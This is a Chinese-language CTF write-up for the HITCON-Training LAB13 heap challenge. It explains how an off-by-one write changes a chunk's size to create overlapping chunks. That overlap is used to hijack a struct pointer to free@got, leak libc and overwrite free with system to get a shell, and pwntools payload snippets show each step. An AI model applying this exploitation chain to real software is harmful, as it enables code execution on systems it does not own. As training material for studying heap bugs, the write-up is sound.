# heapcreator — 堆 off-by-one 改 size 造重叠 → 改 GOT

> 题目：HITCON-Training LAB13 `heapcreator`（我打的那份叫 `chunk`）
> 环境：远程 glibc 2.23；本地用 2.23 或新 glibc 都能打通
> 结果：拿到 shell

## 保护

```
Partial RELRO    → .got 可写
No PIE (0x400000)→ 地址固定，直接改 elf.got
Canary / NX      → 与本题无关
```

## 程序逻辑

```c
struct heap { size_t size; char *content; };   // 0x10 字节
struct heap *heaparray[10];

create: malloc(0x10) 结构体 → 存 size → malloc(size) 内容 → read(content, size)
edit:   read(content, heaparray[idx]->size + 1)   // ★ 漏洞：+1
show:   printf("%s", heaparray[idx]->content)     // 指针 → 任意读
delete: free(content); free(struct); heaparray[idx] = NULL;   // 指针 → 任意调用
```

菜单堆题基本都是这套骨架：**全局数组存结构体指针，结构体里放 size + content 指针**。所以 `show` 被劫持就是任意读，`edit` 就是任意写，`delete` 就是“以 content 指针为参数的函数调用”。

## 漏洞

`edit` 读 `size + 1` 字节，而 `size` 是**申请时填的数字**，不是可用区：

```
malloc(0x18) → chunk 0x20，usable 0x18   ← 刚好贴边，+1 才越界
```

只有 `申请 ≡ 8 (mod 16)` 时才会多出 1 字节。`add(0x18)` 时这 1 字节落在**下一个 chunk 的 size 低字节**上（下一个 chunk 的 prev_size 已经被当前 chunk 的可用区借走了，所以再往后 1 字节正好是 size）。

```
B 用户区: b+0x10 ~ b+0x28（0x18 字节，其中 b+0x20~0x28 是 C 的 prev_size）
b+0x28     ← 第 0x19 字节落在 C 的 size 低字节
```

改成 `0x41` 而不是 `0x40`：

```
0x21 = 0x20 | PREV_INUSE      原值
0x41 = 0x40 | PREV_INUSE      伪造：0x40 的块，前块还在用
```

低位必须保留 1，否则 free 会以为前块空闲、去读 prev_size 往前合并 → 崩。

## 利用链

四块 chunk 布局（两次 add 产生）：

```
[A: struct0 0x20][B: content0 0x20][C: struct1 0x20][D: content1 0x20]
edit(0) 的第 0x19 字节 → C 的 size 低字节
```

四步：

```python
add(0x18, b'A'*0x18)              # 0
add(0x10, b'B'*0x10)              # 1
edit(0, b'A'*0x18 + p8(0x41))     # C 的 size: 0x21 -> 0x41（跨过 D）
delete(1)                          # free(D) 进 0x20；free(C) 按 0x40 进 0x40
add(0x30, payload)                 # struct 拿 D（0x20 档），content 拿 C（0x40 档）
```

`delete` 先 free content 再 free struct，fastbin/tcache 都是 LIFO，所以新结构体落在 D、新内容落在 C —— **结构体字段落进了内容的可写范围**。

payload 偏移（写入起点是 C 的用户区 `c+0x10`）：

| 偏移 | 落点 | 值 |
|---|---|---|
| 0x00~0x10 | C 用户区开头 | 废 |
| 0x10~0x18 | D 的 prev_size（废） | 废 |
| 0x18~0x20 | **D 的 chunk size** | `p64(0x21)` 原样补回 |
| 0x20~0x28 | **新结构体 size** | `p64(7)` |
| 0x28~0x30 | **新结构体 content 指针** | `p64(free_got)` |

```python
add(0x30, b'A'*0x18 + p64(0x21) + p64(7) + p64(elf.got['free']))
```

- 补 `p64(0x21)`：D 的 chunk 头现在包在 C 的数据里，还得当 chunk 用，size 踩坏会 `corrupted`
- `p64(7)`：`edit` 读 `size+1 = 8` 字节，正好一个指针；设 0x100 会把后面 GOT 全写 0
- 从此 `heaparray[1]->content = free@got`：`show` 任意读，`edit` 任意写

## 捞 shell

```python
free_leak = show(1)                          # printf("%s", free@got)
libc_base = free_leak - FREE_OFF
edit(1, p64(libc_base + SYSTEM_OFF))         # free@got = system
add(0x10, b'/bin/sh\x00')                    # content 里就是字符串
delete(2)                                    # free("/bin/sh") → system("/bin/sh")
```

关键理解：`delete` 里 `free(content)` 的参数就是 content 指针，`free@got` 换成 system 后等价于 `system(content)`。所以堆块内容必须是**字符串本身**，不是字符串的地址（那是 ROP 里 `pop rdi` 的写法）。

`delete` 第二句 `free(struct)` 会变成 `system(垃圾)` 报个错，不影响已经拿到的 shell。

## 完整 exp

见同目录 [`templates/heap_off_by_one_overlap.py`](../../templates/heap_off_by_one_overlap.py)（脱敏版），或本仓库 `templates/` 下。

## 踩坑

1. **泄漏只读 6 字节**：`printf("%s")` 输出 6 字节地址后就是 `\nDone !\n`；多读会读到菜单文字，出现“换个 GOT 地址输出还是同一个值”的假象
2. **payload 偏移**：`p64(0x21)` 不能省，它补的是 D 的 chunk 头
3. **`X.size` 设 7**：让 `edit` 正好读 8 字节
4. **`/bin/sh` 写字符串**，不是 `p64(binsh_addr)`
5. **附件 libc 可能和远程不一致**：一次连接里泄漏 `free` 和 `puts`，用 `puts - free` 的差值认版本（远程 `-0x14e60` = glibc 2.23；算出来 base 不页对齐就是版本不对）

## 一句话

1 字节改的是 chunk 的 size，而 size 是堆管理器唯一的真相：改掉它，free/malloc 就按你编的谎分配，把同一段内存发两次。
